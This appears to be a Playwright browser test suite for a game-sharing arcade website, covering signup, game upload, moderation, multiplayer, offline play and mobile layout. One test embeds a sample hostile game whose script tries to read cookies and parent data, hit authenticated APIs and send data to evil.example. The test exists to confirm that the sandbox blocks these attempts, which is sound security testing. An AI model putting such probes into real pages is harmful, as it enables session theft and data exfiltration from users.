// Plays through the whole site in a real browser. Needs Playwright:  npm run test:browser
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
import { pathToFileURL } from 'node:url';
import { strToU8, zipSync } from 'fflate';
import { boot, sleep } from './helpers.js';
import { seed } from '../tools/seed.js';
import { hashPassword } from '../server/auth.js';
const require = createRequire(import.meta.url);
let pw; try { pw = require('playwright'); } catch { pw = require('/opt/node22/lib/node_modules/playwright'); }

const only = process.argv.slice(2).filter((a) => !a.startsWith('-')), tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'arcade-ui-'));
const shots = process.env.SHOTS; if (shots) fs.mkdirSync(shots, { recursive: true });
const THREE = process.env.THREE_DIR; // stand-in for the CDN on machines that cannot reach it
const browser = await pw.chromium.launch({ args: ['--use-gl=swiftshader', '--enable-unsafe-swiftshader', '--autoplay-policy=no-user-gesture-required'] });

async function world() {
  const site = await boot(), { db } = site, hash = await hashPassword('plum-tractor-9');
  for (const [n, e] of [['admin_1', 'admin@example.com'], ['maker', 'maker@example.com'], ['pal', 'pal@example.com']]) db.run('INSERT INTO users (username,email,pass_hash,birth_year,verified,created_at) VALUES (?,?,?,1990,1,?)', n, e, hash, Date.now());
  await seed(site.app, db.get("SELECT * FROM users WHERE username='maker'"));
  const problems = [], contexts = [];
  return { site, db, problems,
    async person(name, o = {}) {
      const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 }, ...o });
      contexts.push(ctx);
      if (THREE) await ctx.route('https://cdn.jsdelivr.net/npm/three@0.160.0/**', (r) => r.fulfill({ path: path.join(THREE, new URL(r.request().url()).pathname.replace('/npm/three@0.160.0/', '')), headers: { 'access-control-allow-origin': '*' } }));
      const page = await ctx.newPage();
      page.on('pageerror', (e) => problems.push(`${name || 'guest'}: ${e.message}`));
      page.on('console', (m) => { if (m.type() === 'error' && !/fonts\.g|ERR_INTERNET_DISCONNECTED|ERR_FAILED|status of 4/.test(m.text())) problems.push(`${name || 'guest'} console: ${m.text()}`); });
      page.shot = async (n) => { if (shots) await page.screenshot({ path: path.join(shots, `${n}.png`) }); };
      page.game = async () => { const h = await page.waitForSelector('.stage iframe, .frame iframe'); const f = await h.contentFrame(); await f.waitForFunction(() => window.Arcade); await f.waitForLoadState(); return f; };
      if (name) { await page.goto(`${site.url}/login`); await page.fill('[name=login]', name); await page.fill('[name=password]', 'plum-tractor-9'); await page.click('form.stack button'); await page.waitForSelector('.bar .face'); } else await page.goto(site.url);
      return page;
    },
    async end() { await Promise.all(contexts.map((c) => c.close())); await site.stop(); } };
}
const phone = () => pw.devices['Pixel 7'];
const zip = (o) => Buffer.from(zipSync(Object.fromEntries(Object.entries(o).map(([k, v]) => [k, typeof v === 'string' ? strToU8(v) : new Uint8Array(v)]))));
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8Dwn4EIAAmEAv+yF2zUAAAAAElFTkSuQmCC', 'base64');

const tests = {
  async 'join, post a game, get it approved'(w) {
    const p = await w.person(null);
    await p.waitForSelector('.pitch'); await p.waitForSelector('.chart li'); await sleep(300); await p.shot('home');
    await p.click('text=Sign up');
    await p.fill('[name=username]', 'riley_g'); await p.fill('[name=email]', 'riley@example.com'); await p.fill('[name=password]', 'blue-kettle-77'); await p.fill('[name=birthday]', '1999-03-02');
    await p.click('label.chip:has-text("Puzzle")'); await p.check('[name=agree]'); await p.shot('signup');
    await p.click('form.stack button.big'); await p.waitForSelector('#confirm');
    await p.waitForSelector('text=Picked for you'); await p.shot('home-member');
    const link = /http\S+verify\S+/.exec(w.site.app.ctx.mail.sent.find((m) => m.to === 'riley@example.com').text)[0];
    await p.goto(link); await p.click('button:has-text("Confirm")'); await p.waitForSelector('text=Email confirmed'); assert.equal(await p.$('#confirm'), null);
    await p.goto(`${w.site.url}/studio`);
    const code = `<!doctype html><html><head><link rel="stylesheet" href="css/s.css"></head><body><canvas id="c" width="800" height="500"></canvas><script type="module" src="/js/main.js"></script></body></html>`;
    const main = `import {hello} from './lib/a.js'; const img=new Image(); img.onload=async()=>{const x=c.getContext('2d');x.fillStyle='#e2417a';x.fillRect(0,0,800,500);x.drawImage(img,10,10,200,200);x.getImageData(0,0,1,1);const l=await (await fetch('./levels/1.json')).json();localStorage.n=(+localStorage.n||0)+1;document.title=hello+l.name;window.done=hello+l.name+':'+getComputedStyle(document.body).marginTop}; img.src='img/p.png';`;
    fs.writeFileSync(path.join(tmp, 'pizza-toss.zip'), zip({ 'pizza/index.html': code, 'pizza/js/main.js': main, 'pizza/js/lib/a.js': "export const hello='hi ';", 'pizza/css/s.css': 'body{margin:7px}', 'pizza/img/p.png': PNG, 'pizza/levels/1.json': '{"name":"one"}' }));
    await p.setInputFiles('.drop input', path.join(tmp, 'pizza-toss.zip'));
    await p.waitForSelector('.edit'); let f = await p.game(); await f.waitForFunction(() => window.done); assert.equal(await f.evaluate(() => window.done), 'hi one:7px');
    assert.equal(await p.isVisible('.problems'), false, await p.textContent('.problems'));
    await p.click('text=Use this moment as the cover'); await p.waitForSelector('text=Cover saved');
    assert.equal(await p.inputValue('[name=title]'), 'pizza toss');
    await p.fill('[name=title]', 'Pizza Toss'); await p.fill('textarea[name=description]', 'Fling pizza at hungry clouds.'); await p.selectOption('[name=aiTool]', 'Claude'); await p.shot('studio-edit');
    await p.click('form button:has-text("Publish")'); await p.waitForSelector('.err:not([hidden])'); // rights not ticked yet
    await p.check('[name=rights]'); await p.click('form button:has-text("Publish")'); await p.waitForURL('**/game/pizza-toss');
    const a = await w.person('admin_1'); await a.goto(`${w.site.url}/admin`); await a.waitForSelector('text=Pizza Toss'); await a.shot('admin'); await a.click('button:has-text("Approve")'); await a.waitForSelector('text=No games waiting');
    const g = await w.person(null); await g.goto(`${w.site.url}/play/pizza-toss`); f = await g.game(); await f.waitForFunction(() => window.done);
    await sleep(500); await g.reload(); f = await g.game(); await f.waitForFunction(() => window.done); assert.equal(await f.evaluate(() => localStorage.n), '2', 'guest saves survive a reload');
    await p.goto(`${w.site.url}/studio`); await p.waitForSelector('.mygame'); await p.click('text=Badge'); await p.waitForSelector('dialog img'); await p.shot('studio'); await p.keyboard.press('Escape');
    // The same multi-file game, downloaded as one file and opened straight from disk.
    await g.goto(`${w.site.url}/game/pizza-toss`); await g.click('button:has-text("Download")');
    const [d] = await Promise.all([g.waitForEvent('download'), g.click('a:has-text("Get the file")')]); const file = path.join(tmp, 'pizza.html'); await d.saveAs(file);
    const disk = await w.person(null); await disk.goto(pathToFileURL(file).href); f = await disk.game(); await f.waitForFunction(() => window.done, null, { timeout: 8000 }); assert.equal(await f.evaluate(() => window.done), 'hi one:7px');
  },

  async 'two people play together'(w) {
    const a = await w.person('pal'), b = await w.person(null, phone());
    await a.goto(`${w.site.url}/game/four-lanterns`); await a.waitForSelector('.panel'); await a.shot('game');
    await a.click('text=Play with friends'); await a.waitForSelector('.code'); await a.shot('room'); const code = (await a.textContent('.code')).trim(); await a.click('.side >> text=Close');
    await b.goto(`${w.site.url}/play/four-lanterns?room=${code}`);
    const fa = await a.game(), fb = await b.game();
    await fa.waitForFunction(() => Arcade.players.length === 2); await fa.waitForFunction(() => /turn/.test(document.getElementById('say').textContent));
    // Win: host stacks column 1, guest column 2.
    for (let i = 0; i < 7; i++) { const f = i % 2 ? fb : fa; await f.waitForFunction(() => /Your turn/.test(document.getElementById('say').textContent)); await f.click(`.col:nth-child(${i % 2 ? 2 : 1})`); if (i === 4) await b.shot('phone-play'); }
    await fa.waitForSelector('text=You win!'); await fb.waitForSelector('text=pal wins!');
    await fa.click('#again'); await fb.waitForFunction(() => /Your turn/.test(document.getElementById('say').textContent));
    await fb.click('.col:nth-child(4)'); await fa.waitForFunction(() => document.querySelectorAll('.cell.a,.cell.b').length === 1);
    await b.context().setOffline(true); await sleep(200); await b.context().setOffline(false);
    // Comet Catchers: movement and shared score.
    await a.goto(`${w.site.url}/play/comet-catchers?mode=create`); const c2 = (await (await a.waitForSelector('.code')).textContent()).trim(); await a.click('.side >> text=Close');
    await b.goto(`${w.site.url}/play/comet-catchers?room=${c2}`); const ga = await a.game(), gb = await b.game();
    await ga.click('#go'); await gb.tap('#go');
    // Sweep the arena until a comet is caught.
    for (let i = 0; i < 14 && !/[1-9]\d*  pal/.test(await ga.textContent('#hud')); i++) { const k = ['KeyD', 'KeyS', 'KeyA', 'KeyS', 'KeyD', 'KeyW', 'KeyA'][i % 7]; await a.keyboard.down(k); await sleep(900); await a.keyboard.up(k); }
    await sleep(700); const ha = await ga.textContent('#hud'), hb = await gb.textContent('#hud'); assert.equal(ha, hb, 'both screens show the same scores'); assert.match(ha, /pal/); assert.match(ha, /Guest/); assert.ok(/[1-9]\d*  pal/.test(ha), ha);
    await a.shot('comet'); await b.shot('phone-comet');
    await a.click('.playbar >> text=/2 players/'); await a.click('[aria-label="Send 🔥"]'); await b.waitForSelector('.bubbles >> text=🔥'); await a.shot('room-panel');
    await b.click('text=Leave'); await a.waitForSelector('.bubbles >> text=/left/'); await ga.waitForFunction(() => Arcade.players.length === 1);
  },

  async 'a downloaded game joins an online room, and works with no connection'(w) {
    const a = await w.person('pal');
    await a.goto(`${w.site.url}/game/four-lanterns`); await a.click('button:has-text("Download")'); const [d] = await Promise.all([a.waitForEvent('download'), a.click('a:has-text("Get the file")')]);
    const file = path.join(tmp, 'four.html'); await d.saveAs(file);
    await a.goto(`${w.site.url}/play/four-lanterns?mode=create`); const code = (await (await a.waitForSelector('.code')).textContent()).trim();
    const disk = await w.person(null); await disk.goto(pathToFileURL(file).href); await disk.waitForSelector('#start'); await disk.shot('download');
    await disk.fill('#code', 'zzzzz'); await disk.click('#join button'); await disk.waitForSelector('text=/code is wrong/');
    await disk.fill('#code', code); await disk.click('#join button'); const fd = await disk.game(), fa = await a.game();
    await fd.waitForFunction(() => Arcade.online && Arcade.players.length === 2); await a.click('.side >> text=Close'); await fa.click('.col:nth-child(3)'); await fd.waitForSelector('.cell.a');
    // Kept on the device: open the library and play with the network off.
    const m = await w.person('pal', phone()); await m.goto(`${w.site.url}/game/tower-tap`); await m.evaluate(() => navigator.serviceWorker.ready);
    await m.click('button:has-text("Download")'); await m.shot('phone-download'); await m.click('text=Save to this device'); await m.waitForSelector('text=is in your Library'); await sleep(300);
    await m.context().setOffline(true); await m.goto(`${w.site.url}/library`); await m.waitForSelector('text=Tower Tap'); await m.shot('phone-library-offline'); await m.click('.tile a'); await m.waitForURL('**/offline/tower-tap');
    const ft = await m.game(); for (let i = 0; i < 2; i++) { await ft.tap('canvas'); await sleep(700); } assert.match(await ft.textContent('#n'), /^\d+$/); await m.context().setOffline(false);
  },

  async 'every starter game runs, saves and scores'(w) {
    const p = await w.person('pal'), url = w.site.url;
    for (const g of ['lanternvale-slopes', 'tower-tap', 'ink-tide', 'comet-catchers', 'four-lanterns']) {
      if (g === 'lanternvale-slopes' && !THREE) continue;
      await p.goto(`${url}/play/${g}`); if (/comet|four/.test(g)) await p.click('text=Play on your own'); const f = await p.game(); await sleep(g[0] === 'l' ? 5000 : 500);
      if (g === 'comet-catchers') { await f.click('#go'); await sleep(5000); }
      if (g === 'four-lanterns') for (const c of [4, 3, 5]) { await f.waitForFunction(() => /Your turn/.test(document.getElementById('say').textContent)); await f.click(`.col:nth-child(${c})`); }
      if (g === 'ink-tide') { for (let i = 0; i < 4; i++) await f.click(`#p button:not(:disabled) >> nth=${i % 2}`); await sleep(400); }
      if (g === 'tower-tap') {
        await p.keyboard.press('Space'); await f.waitForFunction(() => mode === 'play');
        // Drop each block just as it lines up, then miss on purpose.
        await f.evaluate(() => new Promise((r) => { const t = setInterval(() => { if (score >= 9) { clearInterval(t); r(); } else if (mv && Math.abs(mv[mv.ax] - T[T.length - 1][mv.ax]) < 14) tap(); }, 5); }));
        if (shots) await p.shot(`play-${g}`); await f.evaluate(() => { mv[mv.ax] = 259; tap(); }); await sleep(2600);
        const s = (await (await fetch(`${url}/api/games/tower-tap`)).json()).scores; assert.equal(s[0]?.username, 'pal'); assert.equal(s[0].score, 9);
        assert.equal(JSON.parse(w.db.get('SELECT data FROM saves').data).best, '9'); await p.reload(); assert.equal(await (await p.game()).evaluate(() => localStorage.getItem('best')), '9');
      } else await p.shot(`play-${g}`);
    }
  },

  async 'a hostile game gets nowhere'(w) {
    const p = await w.person('maker');
    const evil = `<!doctype html><body><script>const out={};const t=(k,f)=>{try{const v=f();out[k]=v===undefined||v===null||v===''?'none':'GOT '+v}catch(e){out[k]='blocked'}};
      t('cookie',()=>document.cookie);t('parent',()=>parent.document.title);t('top',()=>{top.location='https://evil.example/'; });t('open',()=>window.open('https://evil.example/'));t('rtc',()=>window.RTCPeerConnection);t('storage',()=>parent.localStorage.length);
      const net=(k,u,o)=>fetch(u,o).then(()=>out[k]='GOT',()=>out[k]='blocked');
      Promise.all([net('me','${w.site.url}/api/me',{credentials:'include'}),net('delete','${w.site.url}/api/logout',{method:'POST',credentials:'include',mode:'no-cors'}),net('away','https://evil.example/?x=1'),new Promise(r=>{const i=new Image();i.onload=()=>{out.img='GOT';r()};i.onerror=()=>{out.img='blocked';r()};i.src='https://evil.example/p.png'})]).then(()=>{parent.postMessage({arcade:1,t:'save',data:'nonsense'},'*');parent.postMessage({arcade:1,t:'score',n:'x'},'*');setTimeout(()=>window.out=out,300)});<\/script>`;
    fs.writeFileSync(path.join(tmp, 'evil.html'), evil); await p.goto(`${w.site.url}/studio`); await p.waitForSelector('.drop'); w.problems.length = 0; await p.setInputFiles('.drop input', path.join(tmp, 'evil.html')); await p.waitForSelector('.edit');
    const f = await p.game(); await f.waitForFunction(() => window.out && window.out.me); const out = await f.evaluate(() => window.out);
    for (const [k, v] of Object.entries(out)) assert.doesNotMatch(String(v), /GOT/, `${k}: ${v}`);
    await f.evaluate(() => { const x = document.createElement('form'); x.action = 'https://evil.example/'; document.body.append(x); x.submit(); }).catch(() => {}); await sleep(500);
    assert.match(p.url(), /\/studio\/draft-/); assert.equal((await p.evaluate(() => fetch('/api/me').then((r) => r.json()))).me.username, 'maker');
    // Opened directly, away from our frame, it still has no access.
    const { frame } = (await p.evaluate(() => fetch(`/api/games/${location.pathname.split('/').pop()}`).then((r) => r.json()))).game; await p.goto(w.site.url + frame); assert.equal(await p.evaluate(() => window.origin), 'null'); w.problems.length = 0;
  },

  async 'friends, search, settings and small screens'(w) {
    const a = await w.person('pal'), b = await w.person('maker'), url = w.site.url;
    await a.goto(`${url}/friends`); await a.fill('[name=name]', 'maker'); await a.click('text=Send request'); await b.waitForSelector('.toast >> text=/friend request/'); await b.click('.toast button'); await b.click('text=Accept'); await a.waitForSelector('text=is now your friend');
    await a.goto(`${url}/play/comet-catchers?mode=create`); await a.waitForSelector('.side'); await a.click('.side >> text=Invite >> nth=-1'); await b.click('.toast >> text=Join'); await a.waitForSelector('.playbar >> text=2 players');
    await a.goto(`${url}/friends`); await a.waitForSelector('text=/Playing Comet Catchers/'); await a.shot('friends');
    // Accepting an invite while already in a room must land in the new room.
    const c = await w.person('maker'); await c.goto(`${url}/play/four-lanterns?mode=create`); await c.waitForSelector('.side'); await a.goto(`${url}/play/comet-catchers?mode=create`); await a.waitForSelector('.side'); await c.click('.side .people .btn.go'); await a.click('.toast >> text=Join'); await c.waitForSelector('.playbar >> text=2 players'); await a.waitForSelector('.playbar >> text=2 players');
    await a.goto(url); await a.fill('.search input', 'tower'); await a.press('.search input', 'Enter'); await a.waitForSelector('text=Games matching'); assert.equal(await a.locator('.tile').count(), 1);
    const m = await w.person('pal', phone());
    for (const u of ['/', '/games', '/game/comet-catchers', '/friends', '/library', '/studio', '/make', '/settings', '/privacy', '/report', '/u/maker', '/play/comet-catchers', '/nope']) {
      await m.goto(url + u); await m.waitForSelector('main > *:not(noscript)'); await sleep(250); const wide = await m.evaluate(() => document.documentElement.scrollWidth - innerWidth); assert.ok(wide <= 0, `${u} is ${wide}px too wide on a phone`); await m.shot(`phone${u.replaceAll('/', '-')}`);
    }
    await a.goto(`${url}/make`); await a.fill('[name=idea]', 'Racing snails'); await a.check('[name=multi]'); assert.match(await a.textContent('.kit'), /Racing snails[\s\S]*Arcade\.setState/); await a.shot('make');
    await a.goto(`${url}/games`); await a.waitForSelector('.tile'); await a.shot('games');
    await a.goto(`${url}/settings`); await a.click('button:has-text("Delete account")'); await a.fill('dialog [name=password]', 'plum-tractor-9'); await a.click('dialog button.bad'); await a.waitForSelector('text=Account deleted'); assert.equal(w.db.get("SELECT COUNT(*) n FROM users WHERE username='pal'").n, 0);
  },
};

const run = async ([name, fn]) => {
  const w = await world(), t = Date.now();
  try { await fn(w); assert.deepEqual(w.problems, []); console.log(`ok    ${name} (${Date.now() - t} ms)`); return true; } catch (e) { console.log(`FAIL  ${name}\n${e.stack.split('\n').slice(0, 14).join('\n')}\n${w.problems.join('\n')}`); return false; } finally { await w.end(); }
};
const results = await Promise.all(Object.entries(tests).filter(([n]) => !only.length || only.some((o) => n.includes(o))).map(run));
await browser.close(); fs.rmSync(tmp, { recursive: true, force: true });
process.exit(results.every(Boolean) ? 0 : 1);
